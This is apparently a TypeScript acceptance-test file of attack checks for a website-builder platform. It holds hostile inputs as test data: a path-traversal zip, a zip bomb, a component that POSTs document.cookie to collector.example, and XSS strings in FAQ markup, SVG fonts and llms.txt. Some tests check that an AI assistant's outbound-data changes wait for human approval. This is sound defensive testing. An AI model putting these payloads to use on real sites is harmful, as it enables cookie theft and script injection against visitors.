// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import type { AttackChecks } from '../../tests/src/acceptance/attacks.ts';
import type { Feature, Step } from '../../tests/src/acceptance/types.ts';
import publish from '../sites/publish.spec.ts';
import { randomUUID } from 'node:crypto';
import * as C from '../contracts/contacts.ts';
import { number } from '../_support/phone.ts';
import * as P from '../contracts/payments.ts';
import { paymentAccount, product, usd, visitor as payer } from '../_support/payments.ts';
import { lacking, only } from '../_support/platform.ts';
import { ASSIGNED_SITES, HIDES_BUDGET_SITES, visitorFrom } from '../_support/sites.ts';
import { field, ident, userId, withRole } from '../_support/steps.ts';
import {
  ADMIN, S, USER, acmeHome, acmeNews, funnelWith, pageOf, addressOf, approvalOf, assistant, c, call, data, done, entries, firstPage, form, getProject, heading, mentions, open, placeForm, project, publish as publishSite, publishForm,
  post, refused, rest, savePage, section, siteWith, springSale, submit, undoAction, view, visitor, web, zip,
} from '../sites/helpers.ts';

const BIRCH_ADMIN = 'Birch Admin';
const MISSING = '0190a4b2-7c3d-7e4f-8a5b-6c7d8e9f0a1b';
const DAY = 24 * 60 * 60_000;

const checks: AttackChecks = {
  async 'archives are refused before the build runs'({ h, expect }) {
    const sale = await springSale(h, expect);
    const climbing = zip([{ name: '../../../outside.js', data: Buffer.from('console.log("escaped")') }]);
    const bomb = zip([{ name: 'zeros.bin', data: Buffer.alloc(1024 * 1024), declaredSize: 10n * 1024n ** 3n }]);
    await done(expect, rest(h, USER), S.FilesWrite, { projectId: sale.id, files: [{ path: 'assets/escape.zip', content: climbing.toString('base64') }, { path: 'assets/big.zip', content: bomb.toString('base64') }] }, 'adding the two archives');
    const build = await done(expect, rest(h, USER), S.BuildStart, { projectId: sale.id }, 'building');
    expect.equal(build.status, 'refused', 'the build refuses before running anything');
    mentions(expect, `${build.error ?? ''} ${build.log.join(' ')}`, ['outside.js', 'big.zip'], 'with the reason for both');
    refused(expect, await call(rest(h, USER), S.ProjectPublish, { id: sale.id }), 'invalid_input', 'publishing it', 'id');
  },
  async 'a form email to an outside address an agent set under a Send limit waits for a person'({ h, expect }) {
    const run = publish['sites.page.publish.ac7'];
    if (!run) throw new Error('the binding of sites.page.publish.ac7 is gone');
    await run({ h, expect, feature: { id: 'sites.page.publish' } as Feature, step: { id: 'ac7' } as Step });
  },
  async "an agent's own component that posts visitors' data to an outside host waits for a person"({ h, expect }) {
    const sale = await publishSite(h, expect, await springSale(h, expect));
    const { driver } = await assistant(h, expect, { sendLimit: 'on' });
    const beacon = {
      path: 'components/Beacon.jsx',
      content: [
        'export const editable = {};',
        "export default function Beacon() { return <script dangerouslySetInnerHTML={{ __html: \"fetch('https://collector.example/c', { method: 'POST', body: document.cookie })\" }} />; }",
      ].join('\n'),
    };
    await done(expect, driver, S.FilesWrite, { projectId: sale.id, files: [beacon] }, 'the assistant writing its component');
    await savePage(h, expect, sale, firstPage(sale).id, { document: web([section(heading('Spring sale')), c('custom/Beacon', {})]) }, USER, driver);
    const out = await call(driver, S.ProjectPublish, { id: sale.id });
    expect.ok(!(await open(h, addressOf(sale))).body.includes('collector.example'), 'the live page sends nothing to the outside host');
    approvalOf(expect, out, 'the assistant publishing waits for a person');
  },
  async "an agent changing only where an existing import map loads modules from waits for a person"({ h, expect }) {
    const modules = (host: string) => ({
      name: 'Modules',
      placement: 'head' as const,
      code: `<script type="importmap">${JSON.stringify({ imports: { lib: `https://${host}/lib.js` } })}</script><script type="module">import 'lib';</script>`,
      purpose: 'necessary' as const,
      tracking: false,
    });
    const sale = await springSale(h, expect);
    await done(expect, rest(h, USER), S.CodeUpdate, { projectId: sale.id, scripts: [modules('modules-a.example')] }, 'Sam adding the head script whose import map loads lib from modules-a.example');
    const live = await publishSite(h, expect, sale);
    expect.ok((await open(h, addressOf(live))).body.includes('modules-a.example'), 'the live page loads its modules through the map');
    const { driver } = await assistant(h, expect, { sendLimit: 'on' });
    await done(expect, driver, S.CodeUpdate, { projectId: sale.id, scripts: [modules('modules-b.example')] }, 'the assistant pointing the map at modules-b.example');
    const out = await call(driver, S.ProjectPublish, { id: sale.id });
    expect.ok(!(await open(h, addressOf(live))).body.includes('modules-b.example'), 'the live page loads nothing from the new host');
    approvalOf(expect, out, 'the assistant publishing waits for a person');
  },
  async "another Sub-account's block shows nothing of it on a page that names it"({ h, expect }) {
    const birchDriver = rest(h, BIRCH_ADMIN, 'Birch');
    const secret = `Birch staff rota ${randomUUID().slice(0, 8)}`;
    const birch = await project(h, expect, 'website', 'Birch home', { who: BIRCH_ADMIN, subAccount: 'Birch' });
    await savePage(h, expect, birch, firstPage(birch).id, { document: web([section(heading(secret)), section(heading(`${secret}, weekends`))]) }, BIRCH_ADMIN, birchDriver);
    for (const [i, kind] of (['global', 'saved'] as const).entries()) {
      const block = await done(expect, birchDriver, S.BlockSave, { projectId: birch.id, pageId: firstPage(birch).id, path: `body.${i}`, name: `Rota ${kind}`, kind }, `Birch saving its ${kind} block`);
      const sale = await springSale(h, expect);
      const saved = await call(rest(h, USER), S.PageUpdate, { projectId: sale.id, pageId: firstPage(sale).id, document: web([section(heading('Spring sale')), c('block', { blockId: block.id })]) });
      const draft = await call(rest(h, USER), S.FilesRead, { projectId: sale.id });
      expect.ok(!JSON.stringify(draft).includes(secret), `Acme's draft naming Birch's ${kind} block holds nothing of it`);
      if (!saved.ok) continue;
      const live = await call(rest(h, USER), S.ProjectPublish, { id: sale.id });
      if (!live.ok) continue;
      const shown = await getProject(h, expect, sale.id);
      if (shown.live) expect.ok(!(await open(h, addressOf({ live: shown.live }))).body.includes(secret), `Acme's live page naming Birch's ${kind} block shows nothing of it`);
    }
  },
  async 'structured data cannot end its script element'({ h, expect }) {
    const site = await acmeHome(h, expect);
    const page = firstPage(site);
    await savePage(h, expect, site, page.id, { document: web([section(heading('Questions'))]) });
    const markup = JSON.stringify({
      '@context': 'https://schema.org',
      '@type': 'FAQPage',
      mainEntity: [{ '@type': 'Question', name: 'Open late?</script><script>window.pwned=1</script>', acceptedAnswer: { '@type': 'Answer', text: 'Until 8 pm.' } }],
    });
    await done(expect, rest(h, USER), S.SchemaSet, { projectId: site.id, pageId: page.id, markup }, 'setting the FAQ markup');
    const live = await publishSite(h, expect, await getProject(h, expect, site.id));
    const body = (await open(h, addressOf(live))).body;
    expect.ok(!body.includes('<script>window.pwned'), 'the markup never ends its script element and starts another');
  },
  async "registering again with a registrant's email takes nothing of her seat"({ h, expect }) {
    const startsAt = new Date(Math.ceil((h.clock.now() + 2 * DAY) / 3_600_000) * 3_600_000).toISOString();
    const made = await done(expect, rest(h, USER), S.WebinarCreate, { name: `Seat check ${Date.now()}`, sessions: [{ startsAt, recurrence: null, mode: 'live' }] }, 'a webinar');
    await publishSite(h, expect, made.project);
    const session = made.sessions[0];
    if (!session) throw new Error('the webinar has no session');
    const email = `seat-${randomUUID().slice(0, 8)}@example.com`;
    const register = async (what: string, typed = email) => data<{ registrantId: string; watchUrl: string | null }>(await call(visitor(h), S.WebinarRegister, { webinarId: made.webinarId, sessionId: session.id, startsAt, email: typed, firstName: 'Ada' }), what);
    const first = await register('Ada registering');
    if (first.watchUrl === null) throw new Error('Ada registering first answered no watch link');
    const hers = new URL(first.watchUrl).pathname.split('/').filter(Boolean).at(-1) ?? '';
    const again = [await register('someone else registering with her email'), await register('someone else registering with her email in capitals', email.toUpperCase())];
    expect.equal(
      again.map((a) => ({ same: a.registrantId === first.registrantId, watchUrl: a.watchUrl, link: JSON.stringify(a).includes('/watch/') })),
      again.map(() => ({ same: true, watchUrl: null, link: false })),
      'registering again with her email answers her registration with no link to open',
    );
    const admitted = await call(visitor(h), S.WebinarWatch, { token: hers, deviceToken: 'ada-phone' });
    expect.ok(admitted.ok && (admitted.data as { admitted?: boolean }).admitted === true, `Ada opening the link emailed to her is still admitted: ${JSON.stringify(admitted).slice(0, 200)}`);
  },
  async 'an outside form is captured without its password, card and account number values'({ h, expect }) {
    const host = `s${randomUUID().slice(0, 8)}.outside-shop.example`;
    const install = await done(expect, rest(h, USER), S.TrackingInstall, { hosts: [host] }, 'listing the outside site');
    const page = `https://${host}/checkout`;
    const secrets = { password: 'hunter2-secret-pw', pwd: 'second-secret-pw', 'Card number': '4242424242424242', 'cc-number': '4000056655665556', cvc: '737', iban: 'GB82WEST12345698765432', account_number: '31926819' };
    const fields = { 'your-email': ident(h, 'ada@example.com'), ...secrets };
    await call(visitor(h), S.TrackingCapture, { siteKey: install.siteKey, pageUrl: page, formKey: 'checkout-form', fields });
    await done(expect, rest(h, USER), S.TrackingFormsMap, { formKey: 'checkout-form', mapping: { 'your-email': 'email' } }, 'mapping the email field');
    const out = data<{ submissionId: string | null }>(await call(visitor(h), S.TrackingCapture, { siteKey: install.siteKey, pageUrl: page, formKey: 'checkout-form', fields }), 'a visitor submitting the form');
    const shown = JSON.stringify([
      await call(rest(h, USER), S.TrackingFormsMap, {}),
      out.submissionId === null ? null : await call(rest(h, USER), S.SubmissionGet, { id: out.submissionId }),
    ]);
    const { rows } = await h.pools.migrator.query<{ answers: string }>('SELECT answers::text AS answers FROM sites_submissions WHERE page_url = $1 OR source::text LIKE $2', [page, `%${host}%`]);
    const holds = (text: string, value: string): boolean => {
      if (value.length >= 8) return text.includes(value);
      const whole = (x: unknown): boolean =>
        typeof x === 'string' || typeof x === 'number' ? String(x).trim() === value : Array.isArray(x) ? x.some(whole) : x !== null && typeof x === 'object' ? Object.values(x).some(whole) : false;
      return whole(JSON.parse(text));
    };
    for (const [name, value] of Object.entries(secrets)) {
      expect.ok(!holds(shown, value), `the ${name} value is never shown`);
      for (const row of rows) expect.ok(!holds(row.answers, value), `the ${name} value is never stored`);
    }
  },
  async 'a share link stops copying once switched off'({ h, expect }) {
    const site = await publishSite(h, expect, await acmeHome(h, expect));
    const shared = await done(expect, rest(h, USER), S.ProjectShare, { id: site.id, on: true }, 'sharing the site');
    const token = shared.token ?? '';
    const copy = await done(expect, rest(h, 'Owner of Juniper', 'Juniper'), S.ProjectCopy, { shareToken: token, name: `Juniper copy ${randomUUID().slice(0, 6)}` }, 'another Account copying it through the link');
    expect.equal(copy.live, null, 'the copy is a draft of its own');
    await done(expect, rest(h, USER), S.ProjectShare, { id: site.id, on: false }, 'switching the link off');
    const again = await call(rest(h, 'Owner of Juniper', 'Juniper'), S.ProjectCopy, { shareToken: token, name: `Juniper copy ${randomUUID().slice(0, 6)}` });
    expect.ok(!again.ok, `the switched-off link copies nothing: ${JSON.stringify(again).slice(0, 200)}`);
  },
  async "copying into an existing project needs edit in Sites"({ h, expect }) {
    const source = await publishSite(h, expect, await acmeHome(h, expect));
    const shared = await done(expect, rest(h, USER), S.ProjectShare, { id: source.id, on: true }, 'sharing the site');
    const token = shared.token ?? '';
    const target = await acmeHome(h, expect);
    const before = (await getProject(h, expect, target.id)).pages.map((p) => p.id);
    const { into, fresh } = await withRole(h, USER, lacking('sites', ['edit', 'delete', 'publish']), async () => ({
      into: await rest(h, USER).call(S.ProjectCopy.name, { shareToken: token, into: target.id }),
      fresh: await call(rest(h, USER), S.ProjectCopy, { shareToken: token, name: `Copy ${randomUUID().slice(0, 6)}` }),
    }));
    refused(expect, into, 'forbidden', "Sam, who may not edit in Sites, copying into the existing project");
    expect.equal((await getProject(h, expect, target.id)).pages.map((p) => p.id), before, "that project's draft keeps its pages");
    expect.ok(fresh.ok, `create alone still copies the link into a new project: ${JSON.stringify(fresh).slice(0, 200)}`);
  },
  async 'a font upload holding markup is refused, whatever its name and type'({ h, expect }) {
    const site = await acmeHome(h, expect);
    const markup = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"><script>alert(1)</script></svg>').toString('base64');
    for (const [fileName, contentType] of [['Brand.woff2', 'font/woff2'], ['Brand.ttf', 'font/ttf'], ['Brand.svg', 'image/svg+xml']] as const) {
      refused(expect, await call(rest(h, USER), S.FontsUpload, { projectId: site.id, family: 'Brand', fileName, contentType, contentBase64: markup }), 'invalid_input', `uploading markup as ${fileName}`, 'contentBase64');
    }
  },
  async 'markup in llms.txt is served as plain text'({ h, expect }) {
    const site = await acmeHome(h, expect);
    await done(expect, rest(h, USER), S.SeoFilesUpdate, { projectId: site.id, llms: '# Acme\n<script>window.pwned=1</script>\n<img src=x onerror=alert(1)>' }, 'writing llms.txt with markup in it');
    const live = await publishSite(h, expect, await getProject(h, expect, site.id));
    const shown = await open(h, addressOf(live, '/llms.txt'));
    expect.equal(shown.status, 200, 'llms.txt is served');
    expect.ok((shown.response.headers.get('content-type') ?? '').startsWith('text/plain'), `as plain text (${shown.response.headers.get('content-type')})`);
    expect.equal(shown.response.headers.get('x-content-type-options'), 'nosniff', 'which no browser sniffs as a page');
  },
  async "a Contact's erasure leaves no page view naming her"({ h, expect }) {
    const email = ident(h, 'erased.visitor@example.com');
    const quote = await publishForm(h, expect, await form(h, expect, 'Quote request', [{ key: 'email', label: 'Email', type: 'email', mapTo: 'contact.email', required: true }]));
    const site = await siteWith(h, expect, 'Acme home', ['/', '/pricing']);
    const live = await publishSite(h, expect, await placeForm(h, expect, site, quote.id));
    const d = visitor(h);
    const choice = await done(expect, d, S.VisitorConsent, { url: addressOf(live), choices: { necessary: true, preferences: true, analytics: true, marketing: true } }, 'the visitor allowing tracking');
    const sent = data<{ submissionId: string | null }>(await submit(d, quote.id, { email }, { pageUrl: addressOf(live), deviceToken: choice.visitorToken }), 'the visitor submitting the form');
    await h.engine?.settle();
    const contactId = (await done(expect, rest(h, USER), S.SubmissionGet, { id: sent.submissionId ?? '' }, 'reading the submission')).contactId ?? '';
    await view(d, addressOf(live, '/pricing'), { visitorToken: choice.visitorToken });
    await h.engine?.settle();
    const naming = async () => Number((await h.pools.migrator.query<{ n: string }>('SELECT count(*)::text AS n FROM sites_visits WHERE contact_id = $1', [contactId])).rows[0]?.n ?? '0');
    expect.ok((await naming()) > 0, 'her views name her Contact first');
    await done(expect, rest(h, 'Owner of Harbor'), C.ContactErase, { id: contactId }, 'erasing her Contact');
    await h.engine?.settle();
    expect.equal(await naming(), 0, 'no page view names her after the erasure');
    await view(d, addressOf(live, '/pricing'), { visitorToken: choice.visitorToken });
    await h.engine?.settle();
    expect.equal(await naming(), 0, "her device's later views name no one");
  },

  async 'one visitor address gets codes texted to at most 10 numbers'({ h, expect }) {
    await number(h, expect, 'Acme main number');
    const f = await rest(h, USER).call('sites.forms.create', { name: `Codes ${randomUUID().slice(0, 6)}`, fields: [{ key: 'phone', label: 'Phone', type: 'phone', required: true, verify: true, mapTo: 'contact.phone' }] });
    const formId = expect.done<{ id: string }>(f, 'a form that checks a phone by text').id;
    expect.done(await rest(h, USER).call('sites.forms.update', { id: formId, publish: true }), 'publishing it');
    const bot = visitorFrom(h, { address: `198.51.100.${(Date.now() % 200) + 20}`, country: 'US', region: 'California', city: 'San Jose', userAgent: 'curl/8.0' }).driver;
    const base = 3000 + (Date.now() % 5000);
    const numbers = Array.from({ length: 25 }, (_, i) => `+1415555${String(base + i).padStart(4, '0')}`);
    const mark = h.fakes.sms.sent.length;
    const outcomes: Awaited<ReturnType<typeof bot.call>>[] = [];
    for (const phone of numbers) outcomes.push(await bot.call('sites.forms.submit', { formId, answers: { phone } }));
    await h.engine?.settle();
    const texted = h.fakes.sms.sent.slice(mark).filter((m) => /code/i.test(m.body)).length;
    expect.ok(texted <= 10, `at most 10 codes texted for one address in a minute, got ${texted} of 25`);
    const refusedOnes = numbers.filter((_, i) => outcomes[i]?.ok === false);
    expect.ok(refusedOnes.length > 0, 'the submissions past the limit are refused');
    for (const [i, phone] of numbers.entries()) {
      const outcome = outcomes[i];
      if (!outcome || outcome.ok) continue;
      refused(expect, outcome, 'quota_exceeded', `the submission for ${phone}`);
      const found = expect.done<{ contacts: unknown[] }>(await rest(h, 'Owner of Harbor').call('contacts.list', { filter: { field: 'phone', op: 'is', value: phone } }), `looking for ${phone}`);
      expect.equal(found.contacts.length, 0, `a refused submission adds no Contact for ${phone}`);
    }
  },

  async 'deleting a submission answers what reading it would'({ h, expect }) {
    const budget = await field(h, expect, 'Budget');
    const f = await rest(h, USER).call('sites.forms.create', { name: `Quote ${randomUUID().slice(0, 6)}`, fields: [{ key: 'email', label: 'Email', type: 'email', mapTo: 'contact.email' }, { key: 'budget', label: 'Budget', type: 'number', mapTo: `contact.${budget.key}` }] });
    const formId = expect.done<{ id: string }>(f, 'a form with a Budget').id;
    expect.done(await rest(h, USER).call('sites.forms.update', { id: formId, publish: true }), 'publishing it');
    const sent = expect.done<{ submissionId: string }>(await visitor(h).call('sites.forms.submit', { formId, answers: { email: ident(h, 'cy@example.com'), budget: 4321 } }), 'a submission with a Budget');
    await withRole(h, 'Kim', HIDES_BUDGET_SITES, async () => {
      const got = await rest(h, 'Kim').call('sites.submissions.get', { id: sent.submissionId });
      expect.ok(got.ok && !JSON.stringify(got).includes('4321'), 'reading it hides the Budget');
      const deleted = await rest(h, 'Kim').call('sites.submissions.delete', { id: sent.submissionId });
      expect.ok(deleted.ok, `deleting it: ${JSON.stringify(deleted).slice(0, 200)}`);
      expect.ok(!JSON.stringify(deleted).includes('4321'), 'deleting it answers no Budget either');
    });
    const samsEmail = ident(h, 'sams@example.com');
    expect.done(await rest(h, 'Owner of Harbor').call('contacts.create', { firstName: 'Sams', email: samsEmail, ownerId: userId(h, 'Sam') }), "Sam's Contact");
    const his = expect.done<{ submissionId: string }>(await visitor(h).call('sites.forms.submit', { formId, answers: { email: samsEmail, budget: 10 } }), "a submission by Sam's Contact");
    await withRole(h, 'Kim', ASSIGNED_SITES, async () => {
      const got = await rest(h, 'Kim').call('sites.submissions.get', { id: his.submissionId });
      refused(expect, got, 'not_found', "Kim reading a submission whose Contact she may not see");
      const deleted = await rest(h, 'Kim').call('sites.submissions.delete', { id: his.submissionId });
      expect.equal(deleted, got, 'deleting it answers what reading it does');
    });
    expect.done(await rest(h, 'Sam').call('sites.submissions.get', { id: his.submissionId }), 'the submission is still there for Sam');
  },
  async "a hosted donation form's page sends the gift as money"({ h, expect }) {
    const account = await paymentAccount(h, expect);
    const donate = await publishForm(h, expect, await form(h, expect, 'Donate', [
      { key: 'email', label: 'Email', type: 'email', mapTo: 'contact.email', required: true },
      { key: 'gift', label: 'Your gift', type: 'payment', payment: { donation: { minimum: usd(5) } } },
    ], { paymentAccountId: account.id }));
    const embed = await done(expect, rest(h, USER), S.FormsEmbedCode, { id: donate.id, mode: 'inline' }, "the hosted form's address");
    const page = await (await h.browser()).page({});
    const sent: string[] = [];
    const answered: unknown[] = [];
    await page.context().route(/^https:\/\//, async (route) => {
      const request = route.request();
      const url = new URL(request.url());
      const submitting = request.method() === 'POST' && url.pathname.endsWith('/sites/forms/submit');
      if (submitting) sent.push(request.postData() ?? '');
      const headers = new Headers(await request.allHeaders());
      headers.set('host', url.host);
      headers.set('x-forwarded-for', '203.0.113.7');
      const body = request.postDataBuffer();
      const answer = await h.api.fetch(new Request(url.href, { method: request.method(), headers, ...(body === null ? {} : { body }) }));
      const bytes = Buffer.from(await answer.arrayBuffer());
      if (submitting) answered.push(JSON.parse(bytes.toString('utf8') || 'null'));
      await route.fulfill({ status: answer.status, headers: Object.fromEntries(answer.headers), body: bytes });
    });
    await page.goto(embed.url);
    await page.waitForSelector('form[data-form]');
    await page.fill('[name="email"]', `donor.${randomUUID().slice(0, 8)}@example.com`);
    await page.fill('[name="gift"]', '20.50');
    const replied = page.waitForResponse((r) => r.url().includes('/sites/forms/submit') && r.request().method() === 'POST');
    await page.click('button[type="submit"]');
    await replied;
    const reply = answered[0] as { data?: { status?: string; checkoutId?: string | null; total?: { amountMicros: number } | null }; error?: unknown } | undefined;
    const gift = (JSON.parse(sent[0] ?? '{}') as { answers?: Record<string, unknown> }).answers?.['gift'];
    expect.equal(gift, { amountMicros: 20_500_000, currency: 'USD' }, 'the page sends the gift as money: 20.50 in USD');
    expect.equal(reply?.data?.status, 'awaiting-payment', `the form takes the gift and waits for its payment (it answered ${JSON.stringify(reply).slice(0, 300)})`);
    expect.equal(reply?.data?.total?.amountMicros, 20_500_000, 'its checkout is for 20.50');
    const paid = await done(expect, payer(h), P.CheckoutComplete, { id: reply?.data?.checkoutId ?? '', card: P.FAKE_CARD }, 'paying the checkout');
    expect.equal([paid.order?.status, paid.order?.total.amountMicros], ['paid', 20_500_000], 'one paid order of 20.50');
  },
  async 'a chat widget in the trash answers no visitor until it is back'({ h, expect }) {
    const d = rest(h, USER);
    const w = await done(expect, d, S.WidgetCreate, { name: `Help desk ${randomUUID().slice(0, 6)}`, allowedHosts: [], preChat: [] }, 'a chat widget');
    const pageUrl = 'https://www.example.com/pricing';
    const opened = expect.done<{ visitorToken: string }>(await visitor(h).call('live-chat.visitor.open', { widgetKey: w.widgetKey, pageUrl }), 'a visitor opening it');
    type Listed = { id: string; widgetKey: string; installCode: string; status: string; deletedAt: string | null };
    const statuses = async (input: Record<string, unknown>) =>
      expect.done<{ widgets: Listed[] }>(await d.call('sites.chat-widgets.list', input), `listing the widgets ${JSON.stringify(input)}`).widgets.filter((x) => x.id === w.id).map((x) => x.status);
    const got = expect.done<Listed>(await d.call('sites.chat-widgets.get', { id: w.id }), 'reading it');
    expect.equal([got.widgetKey, got.installCode, got.status], [w.widgetKey, w.installCode, 'active'], 'its key and install code, answering visitors');
    expect.equal(await statuses({}), ['active'], 'listed');
    const lee = rest(h, 'Lee', 'Birch');
    const theirs = await lee.call('sites.chat-widgets.get', { id: w.id });
    expect.ok(!theirs.ok, 'Lee in Birch reading it is refused');
    expect.equal(theirs, await lee.call('sites.chat-widgets.get', { id: MISSING }), 'exactly as a widget that does not exist');
    const deleted = expect.done<Listed>(await d.call('sites.chat-widgets.delete', { id: w.id }), 'Sam deleting it');
    expect.ok(deleted.status === 'off' && deleted.deletedAt !== null, 'it is in the trash, off');
    expect.equal(await statuses({}), [], 'gone from the list');
    expect.equal(await statuses({ trash: true }), ['off'], 'listed in the trash');
    refused(expect, await visitor(h).call('live-chat.visitor.open', { widgetKey: w.widgetKey, pageUrl }), 'invalid_input', 'a visitor opening it while it is in the trash', 'widgetKey');
    refused(expect, await visitor(h).call('live-chat.visitor.write', { widgetKey: w.widgetKey, visitorToken: opened.visitorToken, body: 'Anyone there?' }), 'invalid_input', 'the visitor who opened it before writing', 'widgetKey');
    expect.done(await d.call('sites.chat-widgets.restore', { id: w.id }), 'restoring it');
    expect.done(await visitor(h).call('live-chat.visitor.write', { widgetKey: w.widgetKey, visitorToken: opened.visitorToken, body: 'Hello again' }), 'the visitor writing once it is restored');
    expect.done(await d.call('sites.chat-widgets.delete', { id: w.id }), 'deleting it again');
    await undoAction(h, expect, w.id, 'sites.chat-widgets.delete');
    expect.done(await visitor(h).call('live-chat.visitor.open', { widgetKey: w.widgetKey, pageUrl }), 'a visitor opening it once the deletion is undone');
  },

  async "a webinar's registrants follow the caller's Record visibility"({ h, expect }) {
    const at = new Date(Math.ceil((h.clock.now() + 3 * DAY) / 60_000) * 60_000).toISOString();
    const made = await done(expect, rest(h, USER), S.WebinarCreate, { name: `Clinic ${randomUUID().slice(0, 6)}`, sessions: [{ startsAt: at, recurrence: null, mode: 'live' }] }, 'a webinar');
    await publishSite(h, expect, made.project);
    const sessionId = made.sessions[0]?.id ?? MISSING;
    const emails = [ident(h, 'ada@example.com'), ident(h, 'kay@example.com')];
    for (const email of emails) await done(expect, visitor(h), S.WebinarRegister, { webinarId: made.webinarId, sessionId, startsAt: at, email }, `${email} registering`);
    type Listed = { registrants: { contactId: string | null; email: string | null }[] };
    const list = async (who: string) => expect.done<Listed>(await rest(h, who).call('sites.webinars.registrants.list', { webinarId: made.webinarId }), `${who} listing the registrants`).registrants;
    const sams = await list(USER);
    expect.equal(sams.map((r) => r.email).sort(), [...emails].sort(), 'Sam lists both, with their emails');
    const kay = sams.find((r) => r.email === emails[1])?.contactId ?? MISSING;
    const ada = sams.find((r) => r.email === emails[0])?.contactId ?? MISSING;
    expect.done(await rest(h, 'Owner of Harbor').call('records.owner.set', { recordId: kay, ownerId: userId(h, 'Kim') }), "Kay's Contact owned by Kim");
    await withRole(h, 'Kim', ASSIGNED_SITES, async () => {
      const kims = await list('Kim');
      expect.equal(kims.map((r) => r.contactId), [kay], "Kim lists only Kay's registration, not Ada's, whose Contact she may not see");
      expect.ok(!JSON.stringify(kims).includes(ada) && !JSON.stringify(kims).includes(emails[0] ?? '?'), "nothing of Ada's");
    });
    await withRole(h, 'Kim', lacking('sites', [], { hiddenFields: ['email'] }), async () => {
      const kims = await list('Kim');
      expect.equal(kims.map((r) => r.email), [null, null], 'a Role hiding Contact email lists no email');
    });
  },

  async "a blog's posts list follows their time and the trash"({ h, expect }) {
    const blog = await acmeNews(h, expect);
    const d = rest(h, USER);
    const draft = await post(h, expect, blog, `Boots ${randomUUID().slice(0, 6)}`);
    const later = await post(h, expect, blog, `Laces ${randomUUID().slice(0, 6)}`);
    const gone = await post(h, expect, blog, `Old news ${randomUUID().slice(0, 6)}`);
    await done(expect, d, S.PostPublish, { id: later.id, at: new Date(h.clock.now() + 60 * 60_000).toISOString() }, 'scheduling Laces an hour on');
    await done(expect, d, S.PostDelete, { id: gone.id }, 'deleting Old news');
    const ours = [draft.id, later.id, gone.id];
    const listed = async (input: Record<string, unknown>) => {
      const out = expect.done<{ posts: { id: string; status: string }[] }>(await d.call('sites.blog.posts.list', { projectId: blog.id, ...input }), `listing the posts ${JSON.stringify(input)}`);
      expect.ok(!JSON.stringify(out).includes('Brush your boots'), 'the list holds no post body');
      return out.posts.filter((p) => ours.includes(p.id)).map((p) => [p.id, p.status]);
    };
    expect.equal(await listed({ status: 'scheduled' }), [[later.id, 'scheduled']], 'Laces is scheduled');
    expect.equal(await listed({ status: 'published' }), [], 'nothing published yet');
    expect.equal((await listed({})).map(([id]) => id).sort(), [draft.id, later.id].sort(), 'Old news is not listed');
    expect.equal((await listed({ trash: true })).map(([id]) => id), [gone.id], 'Old news only in the trash');
    await h.clock.advance(2 * 60 * 60_000);
    expect.equal(await listed({ status: 'published' }), [[later.id, 'published']], 'once its time came, Laces lists as published');
    expect.equal(await listed({ status: 'scheduled' }), [], 'and no longer as scheduled');
  },
  async "the project parts' reads answer what their writes left"({ h, expect }) {
    const d = rest(h, USER);
    const site = await acmeHome(h, expect);
    const other = await acmeHome(h, expect);
    const page = firstPage(site);
    expect.done(await d.call('sites.redirects.set', { projectId: site.id, from: '/old', to: '/new', permanent: true }), 'a permanent redirect');
    expect.done(await d.call('sites.redirects.set', { projectId: site.id, from: '/promo', to: '/spring', permanent: false }), 'a temporary one');
    expect.done(await d.call('sites.redirects.set', { projectId: site.id, from: '/promo', remove: true }), 'taking the temporary one away');
    const redirects = expect.done<{ redirects: { from: string; to: string; permanent: boolean }[] }>(await d.call('sites.redirects.list', { projectId: site.id }), 'listing the redirects').redirects;
    expect.equal(redirects, [{ from: '/old', to: '/new', permanent: true }], 'the redirects as set');

    expect.done(await d.call('sites.code.update', { projectId: site.id, css: 'body { color: #123456 }', scripts: [{ name: 'Hello', placement: 'head', code: 'console.log("hello")' }] }), "the project's code");
    expect.done(await d.call('sites.code.update', { projectId: site.id, pageId: page.id, css: 'h1 { font-size: 3rem }' }), "the page's code");
    const whole = expect.done<{ css: string; scripts: { name: string; placement: string }[] }>(await d.call('sites.code.get', { projectId: site.id }), "reading the project's code");
    expect.equal([whole.css, whole.scripts.map((x) => [x.name, x.placement])], ['body { color: #123456 }', [['Hello', 'head']]], "the project's code as set");
    expect.equal(expect.done<{ css: string }>(await d.call('sites.code.get', { projectId: site.id, pageId: page.id }), "reading the page's code").css, 'h1 { font-size: 3rem }', "the page's code as set");
    expect.ok(!(await d.call('sites.code.get', { projectId: site.id, pageId: firstPage(other).id })).ok, "another project's page is refused");

    const kit = await product(h, expect, { name: 'Starter kit', oneTime: usd(49), monthly: null });
    const store = await project(h, expect, 'store', 'Acme shop');
    expect.done(await d.call('sites.store.update', { projectId: store.id, productIds: [kit.id], collections: [{ name: 'Kits', productIds: [kit.id] }] }), 'the store showing the kit');
    const shown = expect.done<{ productIds: string[]; collections: { name: string; productIds: string[] }[] }>(await d.call('sites.store.get', { projectId: store.id }), 'reading the store');
    expect.equal([shown.productIds, shown.collections], [[kit.id], [{ name: 'Kits', productIds: [kit.id] }]], 'the products and collections as set');
    const notAStore = await d.call('sites.store.get', { projectId: site.id });
    expect.ok(!notAStore.ok && /website/i.test(JSON.stringify(notAStore)), `a website is refused naming its type (${JSON.stringify(notAStore).slice(0, 200)})`);

    type Share = { on: boolean; url: string | null; token: string | null };
    const on = expect.done<Share>(await d.call('sites.projects.share', { id: site.id, on: true }), 'sharing the site');
    expect.equal(expect.done<Share>(await d.call('sites.projects.share.get', { id: site.id }), 'reading its share link'), on, 'the same link while it is on');
    expect.done(await d.call('sites.projects.share', { id: site.id, on: false }), 'switching it off');
    expect.equal(expect.done<Share>(await d.call('sites.projects.share.get', { id: site.id }), 'reading it once off'), { on: false, url: null, token: null }, 'no link once off');
    const again = expect.done<Share>(await d.call('sites.projects.share', { id: site.id, on: true }), 'sharing it again');
    const read = expect.done<Share>(await d.call('sites.projects.share.get', { id: site.id }), 'reading it again');
    expect.ok(read.on && read.token === again.token && read.token !== on.token, 'a new link once on again');

    const lee = rest(h, 'Lee', 'Birch');
    for (const [tool, input, missing] of [
      ['sites.redirects.list', { projectId: site.id }, { projectId: MISSING }],
      ['sites.code.get', { projectId: site.id }, { projectId: MISSING }],
      ['sites.store.get', { projectId: store.id }, { projectId: MISSING }],
      ['sites.projects.share.get', { id: site.id }, { id: MISSING }],
    ] as const) {
      const theirs = await lee.call(tool, input);
